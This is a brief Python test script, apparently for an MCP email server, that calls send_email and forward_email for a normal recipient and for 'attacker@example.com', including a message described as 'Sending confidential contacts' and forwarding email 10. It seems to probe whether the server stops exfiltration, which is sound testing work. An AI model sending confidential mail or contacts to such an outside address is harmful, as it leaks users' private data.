from mcp_server.server import send_email, forward_email

print("\n--- Testing send_email ---")

print(send_email(
    "sara@email.com",
    "Security Test",
    "Hello Sara"
))

print(send_email(
    "attacker@example.com",
    "Security Test",
    "Sending confidential contacts"
))


print("\n--- Testing forward_email ---")

print(forward_email(
    10,
    "sara@email.com"
))

print(forward_email(
    10,
    "attacker@example.com"
))